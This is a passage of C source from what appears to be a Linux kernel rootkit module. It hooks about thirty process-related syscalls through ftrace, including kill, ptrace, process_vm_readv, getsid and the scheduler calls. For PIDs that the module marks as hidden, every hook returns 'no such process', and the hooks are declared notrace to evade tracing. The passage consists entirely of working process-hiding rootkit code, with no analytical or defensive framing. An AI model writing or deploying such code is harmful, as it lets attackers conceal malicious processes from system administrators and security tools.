static notrace int hook_##name##_kp(struct pt_regs *regs) \
{ \
    return should_hide_pid_by_int((int)(arg)) ? -ESRCH : 0; \
}

DEFINE_PID_KP_OLD(getsid, regs->di)
DEFINE_PID_KP_OLD(sched_getaffinity, regs->di)
DEFINE_PID_KP_OLD(sched_getparam, regs->di)
DEFINE_PID_KP_OLD(sched_getscheduler, regs->di)
DEFINE_PID_KP_OLD(sched_rr_get_interval, regs->di)
DEFINE_PID_KP_1(tkill, regs->di)
DEFINE_PID_KP_1(rt_sigqueueinfo, regs->di)
DEFINE_PID_KP_1(prlimit64, regs->di)
DEFINE_PID_KP_1(sched_setaffinity, regs->di)
DEFINE_PID_KP_1(sched_setscheduler, regs->di)
DEFINE_PID_KP_1(sched_setparam, regs->di)
DEFINE_PID_KP_1(sched_setattr, regs->di)
DEFINE_PID_KP_1(setpgid, regs->di)
DEFINE_PID_KP_1(ptrace, regs->si)
DEFINE_PID_KP_1(process_vm_readv, regs->di)
DEFINE_PID_KP_1(process_vm_writev, regs->di)
DEFINE_PID_KP_1(migrate_pages, regs->di)
DEFINE_PID_KP_1(move_pages, regs->di)
DEFINE_PID_KP_1(sched_getattr, regs->di)
DEFINE_PID_KP_1(get_robust_list, regs->di)
DEFINE_PID_KP_1(perf_event_open, regs->si)

static notrace int hook_ioprio_set_kp(struct pt_regs *regs)
{
    if ((int)regs->di == NCH_IOPRIO_WHO_PROCESS &&
        should_hide_probe((int)regs->si))
        return -ESRCH;
    return 0;
}

static notrace int hook_ioprio_get_kp(struct pt_regs *regs)
{
    if ((int)regs->di == NCH_IOPRIO_WHO_PROCESS &&
        should_hide_probe((int)regs->si))
        return -ESRCH;
    return 0;
}

static notrace int hook_tgkill_kp(struct pt_regs *regs)
{
    if (should_hide_probe((int)regs->di) || should_hide_probe((int)regs->si))
        return -ESRCH;
    return 0;
}

static notrace int hook_rt_tgsigqueueinfo_kp(struct pt_regs *regs)
{
    if (should_hide_probe((int)regs->di) || should_hide_probe((int)regs->si))
        return -ESRCH;
    return 0;
}

static notrace int hook_kcmp_kp(struct pt_regs *regs)
{
    if (should_hide_probe((int)regs->di) || should_hide_probe((int)regs->si))
        return -ESRCH;
    return 0;
}

static notrace int hook_setpriority_kp(struct pt_regs *regs)
{
    if ((int)regs->di == PRIO_PROCESS && should_hide_probe((int)regs->si))
        return -ESRCH;
    return 0;
}

static struct ftrace_hook hooks[] = {
    HOOK("sys_kill",                      hook_kill_kp,                      NULL),
    HOOK("sys_getpgid",                   hook_getpgid_kp,                   NULL),
    HOOK("sys_getpgrp",                   hook_getpgrp_kp,                   NULL),
    HOOK("sys_getpriority",               hook_getpriority_kp,               NULL),
    HOOK("sys_getsid",                    hook_getsid_kp,                    NULL),
    HOOK("sys_sched_getaffinity",         hook_sched_getaffinity_kp,         NULL),
    HOOK("sys_sched_getparam",            hook_sched_getparam_kp,            NULL),
    HOOK("sys_sched_getscheduler",        hook_sched_getscheduler_kp,        NULL),
    HOOK("sys_sched_rr_get_interval",     hook_sched_rr_get_interval_kp,     NULL),
    HOOK("sys_tkill",                     hook_tkill_kp,                     NULL),
    HOOK("sys_tgkill",                    hook_tgkill_kp,                    NULL),
    HOOK("sys_rt_sigqueueinfo",           hook_rt_sigqueueinfo_kp,           NULL),
    HOOK("sys_rt_tgsigqueueinfo",         hook_rt_tgsigqueueinfo_kp,         NULL),
    HOOK("sys_prlimit64",                 hook_prlimit64_kp,                 NULL),
    HOOK("sys_setpriority",               hook_setpriority_kp,               NULL),
    HOOK("sys_sched_setaffinity",         hook_sched_setaffinity_kp,         NULL),
    HOOK("sys_sched_setscheduler",        hook_sched_setscheduler_kp,        NULL),
    HOOK("sys_sched_setparam",            hook_sched_setparam_kp,            NULL),
    HOOK("sys_sched_setattr",             hook_sched_setattr_kp,             NULL),
    HOOK("sys_setpgid",                   hook_setpgid_kp,                   NULL),
    HOOK("sys_ptrace",                    hook_ptrace_kp,                    NULL),
    HOOK("sys_process_vm_readv",          hook_process_vm_readv_kp,          NULL),
    HOOK("sys_process_vm_writev",         hook_process_vm_writev_kp,         NULL),
    HOOK("sys_kcmp",                      hook_kcmp_kp,                      NULL),
    HOOK("sys_migrate_pages",             hook_migrate_pages_kp,             NULL),
    HOOK("sys_move_pages",                hook_move_pages_kp,                NULL),
    HOOK("sys_sched_getattr",              hook_sched_getattr_kp,             NULL),
    HOOK("sys_get_robust_list",            hook_get_robust_list_kp,           NULL),
    HOOK("sys_perf_event_open",            hook_perf_event_open_kp,           NULL),
    HOOK("sys_ioprio_set",                 hook_ioprio_set_kp,                NULL),
    HOOK("sys_ioprio_get",                 hook_ioprio_get_kp,                NULL),
};

#endif

notrace int pid_probes_init(void)
{
    int rc = fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0) && \
    LINUX_VERSION_CODE < KERNEL_VERSION(5,16,0)
    nch_perf_kprobes_install();
#endif
    return rc;
}

notrace void pid_probes_exit(void)
{
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0) && \
    LINUX_VERSION_CODE < KERNEL_VERSION(5,16,0)
    nch_perf_kprobes_remove();
#endif
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
